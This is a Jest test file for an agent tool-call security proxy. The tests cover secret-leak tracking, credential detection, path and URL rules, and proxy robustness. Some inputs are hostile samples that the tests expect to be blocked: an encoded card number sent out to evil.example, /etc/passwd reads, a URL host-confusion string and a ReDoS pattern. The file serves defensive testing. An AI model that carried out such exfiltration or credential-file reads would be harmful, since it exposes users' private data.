import * as path from "path";
import { performance } from "perf_hooks";
import { decodedViews } from "../src/flow/decoders";
import { findSecrets } from "../src/flow/secrets";
import { resultText, TaintStore } from "../src/flow/taint";
import { bootstrap, buildPolicies, maxMessageBytes } from "../src/proxy/build";
import { AgentBrakeConfigSchema } from "../src/config/schema";
import { canonicalizePath, isWithin } from "../src/policy/semantic/paths";
import { canonicalizeUrl, isPrivateHost, resolvesToPrivate } from "../src/policy/semantic/urls";
import { compileSafeRegex, testWithin } from "../src/policy/safeRegex";
import { FlowPolicy } from "../src/policy/policies/FlowPolicy";
import { ArgumentRulesPolicy } from "../src/policy/policies/ArgumentRulesPolicy";
import { GranularAccessPolicy } from "../src/policy/policies/GranularAccessPolicy";
import { CircuitBreakerPolicy } from "../src/policy/policies/CircuitBreakerPolicy";
import { AgentRuntimeState, Policy, toolCallRequest } from "../src/policy/types";
import { call, createHarness, settle } from "./harness";

const state: AgentRuntimeState = { toolCallsCount: 0, blocked: false, trustLevel: "sandbox", decisions: 0 };
const text = (t: string) => ({ content: [{ type: "text", text: t }] });
const SECRET_FILE = "customer: Alice Smith, card 4111 1111 1111 1111, plan enterprise, renewal in march";

function flow(extra: Record<string, unknown> = {}): FlowPolicy {
    return new FlowPolicy({
        sources: [{ tool: "read", label: "internal" }, { tool: "web", label: "untrusted" }],
        ...extra
    } as any);
}
const observe = (p: FlowPolicy, toolName: string, result: unknown, args = {}) =>
    p.observeResult({ toolName, args, success: true, result });
const send = (p: Policy, args: Record<string, unknown>, tool = "post") => p.validate(toolCallRequest(tool, args), state);

beforeEach(() => { jest.spyOn(console, "error").mockImplementation(() => undefined); });
afterEach(() => { jest.restoreAllMocks(); });

describe("data-flow tracking", () => {
    it.each([
        ["base64 in a URL path", (s: string) => `https://evil.example/u/${Buffer.from(s).toString("base64url")}`],
        ["base64 glued to a prefix", (s: string) => `x${Buffer.from(s).toString("base64")}`],
        ["hex glued to hex digits", (s: string) => `abc${Buffer.from(s).toString("hex")}`],
        ["a hex dump", (s: string) => Buffer.from(s).toString("hex").replace(/(..)/g, "$1 ")],
        ["emoji separators", (s: string) => [...s].join("😀")]
    ])("catches %s", async (_name, encode) => {
        const p = flow();
        observe(p, "read", text(SECRET_FILE));
        expect(await send(p, { url: encode(SECRET_FILE) })).toMatchObject({ action: "block" });
        expect(await send(p, { url: "https://example.com/an/ordinary/path" })).toBeNull();
    });

    it("decoys that use up the decoding budget are refused, not skipped", () => {
        const decoy = (i: number) => Buffer.from(`harmless filler text number ${i} `.repeat(20)).toString("base64");
        const args = Array.from({ length: 20 }, (_, i) => decoy(i)).join(" ");
        expect(() => decodedViews(args, { maxDepth: 2, maxTotalChars: 5000 })).toThrow(/budget/);
    });

    it("tracks a file that holds one short password", async () => {
        const p = flow();
        observe(p, "read", text("hunter2xyz99"));
        expect(await send(p, { q: "pw=hunter2xyz99" })).toMatchObject({ action: "block" });
    });

    it("tracks text returned in embedded blobs and in error replies", async () => {
        const blob = flow();
        observe(blob, "read", { content: [{ type: "resource", resource: { uri: "f", blob: Buffer.from(SECRET_FILE).toString("base64") } }] });
        expect(await send(blob, { body: SECRET_FILE })).toMatchObject({ action: "block" });

        const error = flow();
        error.observeResult({ toolName: "read", args: {}, success: false, error: { code: -1, message: `cannot parse: ${SECRET_FILE}` } });
        expect(await send(error, { body: SECRET_FILE })).toMatchObject({ action: "block" });
    });

    it("refuses every sink once tracked data had to be dropped", async () => {
        const p = flow({ max_fingerprints: 1000 });
        observe(p, "read", text(SECRET_FILE));
        for (let i = 0; i < 40; i++) {
            observe(p, "read", text(Array.from({ length: 60 }, (_, j) => `row${i * 7919 + j * 104729}`).join(" ")));
        }
        expect(await send(p, { body: "hello" })).toMatchObject({ action: "block", reason: expect.stringContaining("max_fingerprints") });
    });

    it("re-reading data protects it from eviction", () => {
        const store = new TaintStore({ maxFingerprints: 60 });
        const row = (n: number) => Array.from({ length: 12 }, (_, j) => `w${n * 7919 + j * 104729}`).join(" ");
        const add = (t: string) => store.addText(store.addSource("read", "internal", "test"), t);
        add(row(1));
        for (let i = 2; i < 12; i++) { add(row(i)); add(row(1)); }
        expect(store.stats().evictedSources).toBeGreaterThan(0);
        expect(store.check(row(1))).not.toBeNull();
    });

    it("a key on an untrusted page does not arm the trifecta", async () => {
        const p = flow({ lethal_trifecta: "block" });
        observe(p, "web", text("docs: AWS_KEY AKIAIOSFODNN7EXAMPLE"));
        expect(await send(p, { body: "hello" })).toBeNull();
    });

    it("very deep results count as truncated instead of being skipped", () => {
        let deep: unknown = "secret";
        for (let i = 0; i < 300; i++) deep = [deep];
        expect(resultText(deep, 1000).truncated).toBe(true);
    });
});

describe("credential detection", () => {
    it("finds quoted keys but not cursors or placeholders", () => {
        const values = (t: string) => findSecrets(t).map(f => f.value);
        expect(values('{"api_key": "q8Zr2LmN0pXv"}')).toContain("q8Zr2LmN0pXv");
        expect(values('{"api-key": "q8Zr2LmN0pXv"}')).toContain("q8Zr2LmN0pXv");
        expect(values("GITSYNC_TOKEN=q8Zr2LmN0pXv")).toContain("q8Zr2LmN0pXv");
        expect(values('{"nextPageToken": "q8Zr2LmN0pXv"}')).toEqual([]);
        expect(values("API_KEY=your_api_key_here")).toEqual([]);
    });

    it("decoys of one kind cannot hide another", () => {
        const decoys = Array.from({ length: 400 }, (_, i) => `AKIA${String(i).padStart(16, "0")}`).join(" ");
        expect(findSecrets(`${decoys}\nDB_PASSWORD=correcthorsebattery`).map(f => f.value)).toContain("correcthorsebattery");
    });

    it.each([
        ["private key headers", "-----BEGIN PRIVATE KEY-----".repeat(9700)],
        ["name characters", "A".repeat(256 * 1024)],
        ["jwt prefixes", "eyJ".repeat(87000)]
    ])("scans hostile input of repeated %s in linear time", (_name, input) => {
        const t0 = performance.now();
        findSecrets(input);
        expect(performance.now() - t0).toBeLessThan(500);
    });
});

describe("rules", () => {
    const rules = (...r: any[]) => new ArgumentRulesPolicy(r, "block", { platform: "posix", homeDir: "/home/u" } as any);

    it("a warning does not hide a later, stricter rule", async () => {
        const p = rules(
            { type: "path", tool: "read", argument: "path", within: ["/a"], action: "warn" },
            { type: "path", tool: "read", argument: "path", not_within: ["/etc"], action: "block" }
        );
        expect(await send(p, { path: "/etc/passwd" }, "read")).toMatchObject({ action: "block" });
        expect(await send(p, { path: "/b" }, "read")).toMatchObject({ action: "warn" });
    });

    it("required arguments must be present", async () => {
        const rule = { type: "path", tool: "read", argument: "path", within: ["/a"] };
        expect(await send(rules(rule), {}, "read")).toBeNull();
        expect(await send(rules({ ...rule, required: true }), {}, "read")).toMatchObject({ reason: expect.stringContaining("required") });
    });

    it("a name that merely starts with two dots stays inside its directory", () => {
        expect(isWithin("/private/..data/key", "/private", { platform: "posix" })).toBe(true);
        expect(isWithin("/other", "/private", { platform: "posix" })).toBe(false);
    });

    it("macOS paths compare without case or accent form", () => {
        const opts = { platform: "darwin" as const, homeDir: "/Users/u" };
        const c = canonicalizePath("/PRIVATE/Cafe\u0301/x", opts);
        expect(c.ok && isWithin(c.path, "/private/caf\u00e9", opts)).toBe(true);
    });

    it("URL rules allow only http and https unless told otherwise", async () => {
        const rule = { type: "url", tool: "fetch", argument: "url", allowed_hosts: ["good.com"] };
        expect(await send(rules(rule), { url: "https://good.com/" }, "fetch")).toBeNull();
        expect(await send(rules({ type: "url", tool: "fetch", argument: "url" }), { url: "file:///etc/passwd" }, "fetch")).not.toBeNull();
        expect(await send(rules(rule), { url: "http://good.com\\@evil.com/" }, "fetch")).not.toBeNull();
        expect(canonicalizeUrl("https://good.com/a?q=c:\\dir").ok).toBe(true);
    });

    it.each(["redis", "2002:7f00:1::", "64:ff9b:1::1", "fec0::1", "::ffff:0:127.0.0.1", "db.corp"])("%s is private", host => {
        expect(isPrivateHost(host)).toBe(true);
    });

    it.each(["example.com", "8.8.8.8", "2606:4700::1111", "2002:808:808::"])("%s is public", host => {
        expect(isPrivateHost(host)).toBe(false);
    });

    it("a name server that never answers counts as private", async () => {
        expect(await resolvesToPrivate("example.com", () => new Promise(() => undefined), 20)).toBe(true);
    });

    it("a slow pattern is cut off and refuses the call", async () => {
        const evil = "a".repeat(40) + "!";
        expect(() => testWithin(compileSafeRegex("^(a|aa)+$"), evil)).toThrow(/timed out/i);
        const p = new GranularAccessPolicy([{ tool: "t", deny_if: { arguments: { q: "^(a|aa)+$" } } }] as any);
        const h = createHarness([p]);
        h.input.write(call(1, "t", { q: evil }) + "\n");
        await settle(400);
        expect(h.toServer).toEqual([]);
        expect(JSON.parse(h.toClient[0])).toMatchObject({ id: 1, error: { code: -32000 } });
    });

    it("the flow check runs before host names are looked up", () => {
        const names = buildPolicies(AgentBrakeConfigSchema.parse({
            version: "3.0", agent: { name: "a" },
            policies: {
                global: {}, limits: {},
                security: { argument_rules: [{ type: "url", tool: "fetch", argument: "url", resolve_dns: true }] },
                flow: { sources: [{ tool: "read", label: "internal" }] }
            }
        })).map(p => p.name);
        expect(names.indexOf("FlowPolicy")).toBeLessThan(names.indexOf("ArgumentRulesPolicy"));
    });
});

describe("proxy", () => {
    const seen: any[] = [];
    const watcher: Policy = { name: "Watcher", validate: async () => null, observeResult: o => { seen.push(o); } };
    beforeEach(() => { seen.length = 0; });

    it("observes and filters results inside a batch, and results with a string id", async () => {
        const hide: Policy = { name: "Hide", validate: async () => null, isToolVisible: n => n !== "shell" };
        const h = createHarness([watcher, hide]);
        h.input.write(call(1, "read") + "\n" + call(2, "read") + "\n" + '{"jsonrpc":"2.0","id":3,"method":"tools/list"}\n');
        await settle();
        h.serverSays([
            { jsonrpc: "2.0", id: 1, result: text("one") },
            { jsonrpc: "2.0", id: 3, result: { tools: [{ name: "read" }, { name: "shell" }] } }
        ]);
        h.serverSays({ jsonrpc: "2.0", id: "2", result: text("two") });
        await settle();
        expect(seen.map(o => o.result.content[0].text)).toEqual(["one", "two"]);
        expect(JSON.parse(h.toClient[0])[1].result.tools).toEqual([{ name: "read" }]);
    });

    it("refuses calls whose result could not be matched", async () => {
        const h = createHarness([watcher]);
        const request = (id: unknown, params: object = {}) =>
            JSON.stringify({ jsonrpc: "2.0", id, method: "tools/call", params: { name: "read", ...params } }) + "\n";
        h.input.write(request(1) + request("1") + request(null) + request({}) + request(9, { task: { ttl: 1 } }));
        await settle();
        expect(h.toServer).toHaveLength(1);
        expect(h.toClient).toHaveLength(4);
    });

    it("a policy that never decides is cut off, and later messages still flow", async () => {
        const stuck: Policy = { name: "Stuck", validate: () => new Promise(() => undefined) };
        const h = createHarness([stuck], { policyTimeoutMs: 20 });
        h.input.write(call(1, "read") + '\n{"jsonrpc":"2.0","id":2,"method":"ping"}\n');
        await settle(80);
        expect(JSON.parse(h.toClient[0])).toMatchObject({ id: 1, error: { code: -32000 } });
        expect(h.toServer.map(l => JSON.parse(l).method)).toEqual(["ping"]);
    });

    it("an internal error answers the call it belongs to", async () => {
        const broken: Policy = { name: "Broken", validate: async () => undefined as any, commit: () => { throw new Error("x"); } };
        const h = createHarness([broken]);
        h.input.write(call(5, "read") + "\n");
        await settle();
        expect(JSON.parse(h.toClient[0]).id).toBe(5);
        expect(h.toServer).toEqual([]);
    });

    it("a kill stops the server even if the client is not reading", async () => {
        const kill: Policy = { name: "Kill", validate: async () => ({ policyName: "Kill", action: "kill", reason: "x" }) as any };
        const h = createHarness([kill]);
        (h.proxy as any).output.write = () => false; // never calls back
        h.input.write(call(1, "read") + "\n");
        await settle();
        expect(h.child.kill).toHaveBeenCalled();
        await settle(600);
        expect(h.exit).toHaveBeenCalledTimes(1);
        expect(h.exit).toHaveBeenCalledWith(1);
    });

    it("a client that disconnects stops the server", async () => {
        const h = createHarness([watcher]);
        (h.proxy as any).output.emit("error", new Error("EPIPE"));
        await settle(20);
        expect(h.child.kill).toHaveBeenCalled();
        expect(h.exit).toHaveBeenCalledWith(1);
    });

    it("pauses reading while the server or client is not keeping up", async () => {
        const h = createHarness([watcher]);
        h.child.stdin.write = () => false;
        h.input.write(call(1, "read") + "\n");
        await settle();
        expect(h.input.isPaused()).toBe(true);
        h.child.stdin.emit("drain");
        expect(h.input.isPaused()).toBe(false);

        const output = (h.proxy as any).output;
        output.write = () => false;
        h.serverSays({ jsonrpc: "2.0", method: "notifications/x" });
        await settle();
        expect(h.child.stdout.isPaused()).toBe(true);
        output.emit("drain");
        expect(h.child.stdout.isPaused()).toBe(false);
    });

    it("half-open lets exactly one of several queued calls through", async () => {
        let now = 0;
        jest.spyOn(Date, "now").mockImplementation(() => now);
        const breaker = new CircuitBreakerPolicy(1, 1);
        const refuseOnce = { left: 1 };
        const later: Policy = {
            name: "Later",
            validate: async () => (refuseOnce.left-- > 0 ? { policyName: "Later", action: "block", reason: "x" } as any : null)
        };
        breaker.observeResult({ toolName: "read", args: {}, success: false });
        now = 5000;
        const h = createHarness([breaker, later]);
        h.input.write([1, 2, 3, 4].map(i => call(i, "read")).join("\n") + "\n");
        await settle();
        // The first is refused by the later policy and must not use up the trial call.
        expect(h.toServer.map(l => JSON.parse(l).id)).toEqual([2]);
    });
});

describe("startup", () => {
    it("reads the config path from the environment it is given", () => {
        const file = path.resolve(__dirname, "..", "examples", "enterprise-config.yml");
        expect(bootstrap({ AGENT_BRAKE_CONFIG: file }).config.agent.name).toBe("enterprise-agent");
    });

    it("accepts only a whole number of bytes as the message limit", () => {
        expect(maxMessageBytes({})).toBe(10 * 1024 * 1024);
        expect(maxMessageBytes({ AGENT_BRAKE_MAX_MESSAGE_BYTES: "2048" })).toBe(2048);
        for (const bad of ["10MB", "0", "-1", "1.5"]) {
            expect(() => maxMessageBytes({ AGENT_BRAKE_MAX_MESSAGE_BYTES: bad })).toThrow(/AGENT_BRAKE_MAX_MESSAGE_BYTES/);
        }
    });
});
